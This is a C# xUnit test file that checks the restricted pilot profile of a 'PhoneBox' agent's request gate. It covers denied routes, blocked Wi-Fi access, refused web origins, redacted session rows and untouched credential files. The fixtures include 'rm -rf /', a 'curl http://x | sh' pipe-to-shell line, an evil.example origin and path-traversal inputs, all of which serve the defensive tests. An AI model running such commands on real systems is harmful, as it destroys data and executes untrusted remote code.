using System.Net;
using System.Net.Http.Headers;
using System.Runtime.CompilerServices;
using System.Security.Cryptography.X509Certificates;
using Microsoft.AspNetCore.Builder;
using Microsoft.AspNetCore.Hosting;
using Microsoft.AspNetCore.Http;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.Logging;
using Microsoft.Extensions.Logging.Abstractions;
using PhoneBox.Agent;
using Xunit;

/// <summary>
/// Upstream's tests exercise the unrestricted agent, so the process default is "profile off" for this test assembly.
/// The pilot tests below always ask for the profile explicitly (constructor/init values), never through the default.
/// </summary>
internal static class PilotTestDefaults
{
    [ModuleInitializer]
    internal static void Init()
    {
        PilotProfile.Active = false;
        // upstream's update tests run against the upstream repository, which production code never trusts
        PilotProfile.TrustedUpdateRepos.Add("ersinkoc/phonebox");
    }
}

/// <summary>
/// The restricted pilot profile behind the agent's real request gate, on real sockets (local, USB tunnel and Wi-Fi ports,
/// the way Program.cs sets them up). Every route answers 200 "reached" when the gate lets a request through, so a 403/401
/// is always the gate's own decision and never a missing route.
/// </summary>
public sealed class PilotProfileTests : IAsyncLifetime
{
    private const string UsbKey = "usb-key-0123456789abcdef0123456789abcdef";
    private const string WifiKey = "wifi-key-0123456789abcdef0123456789abcdef";
    private const string WebhookKey = "hook-key-0123456789abcdef0123456789abcdef";

    private readonly string _root = Path.Combine(Path.GetTempPath(), "pb-pilot-" + Guid.NewGuid());
    private ConfigStore? _store;
    private WebApplication? _app;
    private X509Certificate2? _cert;
    private HttpClient? _http;
    private int _local, _usbPort, _wifi;

    public async Task InitializeAsync()
    {
        Directory.CreateDirectory(_root);
        var config = Path.Combine(_root, "config.json");
        // Wi-Fi is switched ON in the config on purpose: the profile must refuse it anyway
        File.WriteAllText(config, "{\"lan\":{\"enabled\":true,\"token\":\"" + WifiKey + "\",\"webhookToken\":\"" + WebhookKey + "\"}}");
        _store = new ConfigStore(config);
        _cert = Lan.Certificate(_root);
        for (var attempt = 0; ; attempt++)
        {
            (_local, _usbPort, _wifi) = (UsbLink.FreeLoopbackPort(), UsbLink.FreeLoopbackPort(), UsbLink.FreeLoopbackPort());
            if (_local == _usbPort || _local == _wifi || _usbPort == _wifi) continue;
            try { _app = await StartAsync(); break; }
            catch (IOException) when (attempt < 5) { /* a port was taken between picking and binding it */ }
        }
        var thumbprint = _cert.Thumbprint;
        _http = new HttpClient(new SocketsHttpHandler
        {
            UseProxy = false,
            SslOptions = { RemoteCertificateValidationCallback = (_, cert, _, _) => cert is not null && cert.GetCertHashString() == thumbprint },
        }) { Timeout = TimeSpan.FromSeconds(20) };
    }

    private async Task<WebApplication> StartAsync()
    {
        var builder = WebApplication.CreateSlimBuilder();
        builder.Logging.ClearProviders();
        builder.WebHost.UseKestrelHttpsConfiguration();
        builder.WebHost.ConfigureKestrel(k =>
        {
            k.Listen(IPAddress.Loopback, _local);
            k.Listen(IPAddress.Loopback, _usbPort, l => l.UseHttps(_cert!));
            k.Listen(IPAddress.Loopback, _wifi, l => l.UseHttps(_cert!));
        });
        var app = builder.Build();
        var usb = new UsbLink(_usbPort, "pin") { Pilot = true };
        usb.SetKey("serial1", UsbKey);
        var gate = new RequestGate(_local, [$"http://127.0.0.1:{_local}", $"http://localhost:{_local}"], usb, _wifi, _store!,
            _ => false, NullLogger.Instance, pilot: true);
        app.UseRouting();
        app.Use(gate.InvokeAsync);
        app.MapMethods("/{**any}", ["GET", "POST", "PUT", "DELETE", "PATCH", "HEAD"], () => Results.Text("reached"));
        await app.StartAsync();
        return app;
    }

    public async Task DisposeAsync()
    {
        _http?.Dispose();
        if (_app is not null) { await _app.StopAsync(); await _app.DisposeAsync(); }
        _cert?.Dispose();
        try { Directory.Delete(_root, true); } catch (IOException) { }
    }

    private string Url(string via, string path) => via switch
    {
        "local" => $"http://127.0.0.1:{_local}{path}",
        "usb" => $"https://127.0.0.1:{_usbPort}{path}",
        _ => $"https://127.0.0.1:{_wifi}{path}",
    };

    private async Task<HttpStatusCode> Send(string method, string via, string path, string? key, string? origin = null, string? query = null)
    {
        var m = new HttpRequestMessage(new HttpMethod(method), Url(via, path) + query);
        if (key is not null) m.Headers.Authorization = new AuthenticationHeaderValue("Bearer", key);
        if (origin is not null) m.Headers.TryAddWithoutValidation("Origin", origin);
        using var res = await _http!.SendAsync(m, HttpCompletionOption.ResponseHeadersRead);
        return res.StatusCode;
    }

    // ---- allowed: read-only telemetry and session monitoring over USB ----

    [Theory]
    [InlineData("/api/state")]
    [InlineData("/api/stream")]
    [InlineData("/api/config")]
    [InlineData("/api/work")]
    [InlineData("/api/procs")]
    [InlineData("/api/gaming")]
    public async Task TheTabletReadsTelemetryAndSessionsOverUsbWithItsKey(string path) =>
        Assert.Equal(HttpStatusCode.OK, await Send("GET", "usb", path, UsbKey));

    // ---- denied: everything else, on the paths a tablet could use to decide, run or push ----

    [Theory]
    [InlineData("GET", "/api/approvals")]
    [InlineData("POST", "/api/approvals/abc")]
    [InlineData("POST", "/api/approvals/abc/")]
    [InlineData("GET", "/API/APPROVALS")]
    [InlineData("GET", "/api/%61pprovals")]
    [InlineData("POST", "/api/%61pprovals/abc")]
    [InlineData("POST", "/api/run/shortcut1")]
    [InlineData("POST", "/api/controls/command/volume")]
    [InlineData("GET", "/api/trackpad")]
    [InlineData("GET", "/api/widget/page/widget")]
    [InlineData("POST", "/api/procs/kill")]
    [InlineData("POST", "/api/apps/open")]
    [InlineData("POST", "/api/phone/install")]
    [InlineData("POST", "/api/shortcuts/test")]
    [InlineData("GET", "/api/work/conversation")]
    [InlineData("GET", "/api/quotas")]
    [InlineData("GET", "/api/pair")]
    [InlineData("POST", "/api/pair/claim")]
    [InlineData("POST", "/api/push")]
    [InlineData("POST", "/api/notify")]
    [InlineData("POST", "/api/goto")]
    [InlineData("POST", "/api/refresh")]
    [InlineData("POST", "/api/permission/copilot")]
    [InlineData("POST", "/api/bridge/clipboard")]
    [InlineData("GET", "/api/bridge/stream")]
    [InlineData("POST", "/api/phone/battery")]
    [InlineData("POST", "/api/media/play")]
    [InlineData("POST", "/api/volume")]
    [InlineData("GET", "/api/settings")]
    [InlineData("GET", "/api/art")]
    [InlineData("GET", "/api/wallpaper")]
    [InlineData("GET", "/api/shortcuts/icon")]
    [InlineData("POST", "/api/adb/wifi/connect")]
    [InlineData("GET", "/api/state/extra")]
    [InlineData("GET", "/api/state/")]
    [InlineData("GET", "/api/config/export")]
    [InlineData("GET", "/api/../api/approvals")]
    [InlineData("GET", "//api/approvals")]
    public async Task AnythingOutsideTheReadOnlyListIsRefusedAtTheGate(string method, string path) =>
        Assert.Equal(HttpStatusCode.Forbidden, await Send(method, "usb", path, UsbKey));

    [Theory]
    [InlineData("POST")]
    [InlineData("PUT")]
    [InlineData("DELETE")]
    [InlineData("PATCH")]
    [InlineData("HEAD")]
    public async Task AReadOnlyPathStaysReadOnlyForEveryOtherMethod(string method) =>
        Assert.Equal(HttpStatusCode.Forbidden, await Send(method, "usb", "/api/state", UsbKey));

    // ---- authentication failures ----

    [Theory]
    [InlineData(null)]
    [InlineData("")]
    [InlineData("wrong-key-0123456789abcdef0123456789abcd")]
    [InlineData(WifiKey)]
    [InlineData(WebhookKey)]
    public async Task AnAllowedPathStillNeedsTheUsbKey(string? key) =>
        Assert.Equal(HttpStatusCode.Unauthorized, await Send("GET", "usb", "/api/state", key));

    [Fact]
    public async Task AWebPageOriginIsRefusedEvenWithTheRightKey() =>
        Assert.Equal(HttpStatusCode.Forbidden, await Send("GET", "usb", "/api/state", UsbKey, origin: "https://evil.example"));

    // ---- no Wi-Fi channel and no webhook bypass ----

    [Theory]
    [InlineData("GET", "/api/state")]
    [InlineData("GET", "/api/stream")]
    [InlineData("POST", "/api/approvals/abc")]
    [InlineData("POST", "/api/push")]
    [InlineData("POST", "/api/notify")]
    [InlineData("POST", "/api/pair/claim")]
    [InlineData("POST", "/api/run/shortcut1")]
    public async Task TheWifiPortRefusesEverythingWithAnyKey(string method, string path)
    {
        foreach (var key in new[] { null, WifiKey, WebhookKey, UsbKey })
            Assert.Equal(HttpStatusCode.Forbidden, await Send(method, "wifi", path, key));
        Assert.Equal(HttpStatusCode.Forbidden, await Send(method, "wifi", path, null, query: "?token=" + WebhookKey));
    }

    [Fact]
    public void TheWifiLanCheckDeniesEvenValidKeysUnderThePilotProfile()
    {
        var lan = new LanConfig { Enabled = true, Token = WifiKey, WebhookToken = WebhookKey };
        Assert.Equal(Lan.LanAccess.Phone, Lan.AuthorizeRequest(lan, "GET", "/api/state", "", "Bearer " + WifiKey, null));
        Assert.Equal(Lan.LanAccess.Denied, Lan.AuthorizeRequest(lan, "GET", "/api/state", "", "Bearer " + WifiKey, null, pilot: true));
        Assert.Equal(Lan.LanAccess.Denied, Lan.AuthorizeRequest(lan, "POST", "/api/push", "", "Bearer " + WebhookKey, null, pilot: true));
        Assert.Equal(Lan.LanAccess.Denied, Lan.AuthorizeRequest(lan, "POST", "/api/pair/claim", "", null, null, pilot: true));
    }

    // ---- the local port: still the PC's own, but no command, macro, install or remote-input path ----

    [Theory]
    [InlineData("POST", "/api/run/shortcut1")]
    [InlineData("POST", "/api/controls/command/volume")]
    [InlineData("GET", "/api/trackpad")]
    [InlineData("GET", "/api/widget/page/widget")]
    [InlineData("POST", "/api/shortcuts/test")]
    [InlineData("POST", "/api/phone/install")]
    [InlineData("POST", "/api/procs/kill")]
    [InlineData("POST", "/api/apps/open")]
    [InlineData("POST", "/api/clipboard/paste")]
    [InlineData("POST", "/api/docker/abc/stop")]
    public async Task TheLocalPortRefusesCommandMacroInstallAndRemoteInputPaths(string method, string path) =>
        Assert.Equal(HttpStatusCode.Forbidden, await Send(method, "local", path, null));

    [Theory]
    [InlineData("GET", "/api/state")]
    [InlineData("GET", "/api/approvals")]
    [InlineData("POST", "/api/approvals/abc")]
    public async Task TheLocalPortKeepsThePcSideWorking(string method, string path) =>
        Assert.Equal(HttpStatusCode.OK, await Send(method, "local", path, null));

    // ---- revalidation of a stream that stays open ----

    [Fact]
    public void AnOpenStreamIsRevalidatedAgainstTheProfile()
    {
        var usb = new UsbLink(_usbPort, "pin") { Pilot = true };
        usb.SetKey("serial1", UsbKey);
        var gate = new RequestGate(_local, [], usb, _wifi, _store!, _ => false, NullLogger.Instance, pilot: true);
        Assert.True(gate.PhoneAllowed(_usbPort, true, "GET", "/api/stream", "", "Bearer " + UsbKey));
        Assert.False(gate.PhoneAllowed(_usbPort, true, "GET", "/api/approvals", "", "Bearer " + UsbKey));
        Assert.False(gate.PhoneAllowed(_usbPort, true, "GET", "/api/stream", "", "Bearer wrong"));
        Assert.False(gate.PhoneAllowed(_wifi, true, "GET", "/api/stream", "", "Bearer " + WifiKey));
    }

    // ---- profile pieces ----

    [Fact]
    public void ThePhoneListIsExactAndGetOnly()
    {
        Assert.True(PilotProfile.PhoneAllowed("GET", "/api/state"));
        Assert.True(PilotProfile.PhoneAllowed("get", "/API/STATE"));
        Assert.False(PilotProfile.PhoneAllowed("POST", "/api/state"));
        Assert.False(PilotProfile.PhoneAllowed("GET", "/api/state/"));
        Assert.False(PilotProfile.PhoneAllowed("GET", ""));
        Assert.False(PilotProfile.PhoneAllowed("GET", "/"));
    }

    [Fact]
    public async Task NoPermissionPromptIsOfferedToTheTabletUnderThePilotProfile()
    {
        var dir = Path.Combine(_root, "approvals");
        Directory.CreateDirectory(dir);
        var store = new ApprovalStore(new PushStore(NullLogger<PushStore>.Instance, Path.Combine(dir, "events.json")),
            NullLogger<ApprovalStore>.Instance) { Pilot = true };
        var req = new Approval("a1", "claude", "s", "p", "/work/p", "Bash", "rm -rf /", null, 0, long.MaxValue);
        var seen = Interlocked.Exchange(ref ApprovalStore.PhoneLastSeen, long.MaxValue); // a tablet "there" must not matter
        try
        {
            Assert.Null(await store.AskAsync(req, default));
            Assert.Empty(store.Snapshot());
            Assert.False(store.Decide("a1", "allow"));
        }
        finally { Interlocked.Exchange(ref ApprovalStore.PhoneLastSeen, seen); }
    }

    [Fact]
    public async Task QuotaMonitorReadsNoCredentialsUnderThePilotProfile()
    {
        var creds = Path.Combine(_root, "credentials.json");
        File.WriteAllText(creds, "{\"claudeAiOauth\":{\"accessToken\":\"x\"}}");
        var before = File.GetLastAccessTimeUtc(creds);
        var monitor = new QuotaMonitor(NullLogger<QuotaMonitor>.Instance) { Pilot = true, CredentialsPath = creds };
        await monitor.StartAsync(default);
        await (monitor.ExecuteTask ?? Task.CompletedTask).WaitAsync(TimeSpan.FromSeconds(5));
        await monitor.StopAsync(default);
        Assert.Equal(before, File.GetLastAccessTimeUtc(creds));
    }

    [Fact]
    public void CommandWidgetsNeverRunUnderThePilotProfile()
    {
        var runner = new CommandRunner(_store!, NullLogger<CommandRunner>.Instance) { Pilot = true };
        var r = runner.Get("page", "widget", force: true);
        Assert.NotNull(r);
        Assert.False(r!.Ok);
        Assert.Contains("pilot", r.Output);
    }

    [Fact]
    public void SessionRowsLoseWhatTheyWaitForTheirTitleAndPid()
    {
        var row = new AgentSession("id", "claude", "name", "proj", "waiting", "Bash: curl http://x | sh", 1, 1, Pid: 4242, Title: "fix the prod password");
        var red = PilotProfile.Redact(row);
        Assert.Null(red.WaitingFor);
        Assert.Null(red.Title);
        Assert.Null(red.Pid);
        Assert.Equal("waiting", red.Status);
        Assert.Equal("claude", red.Tool);
    }
}
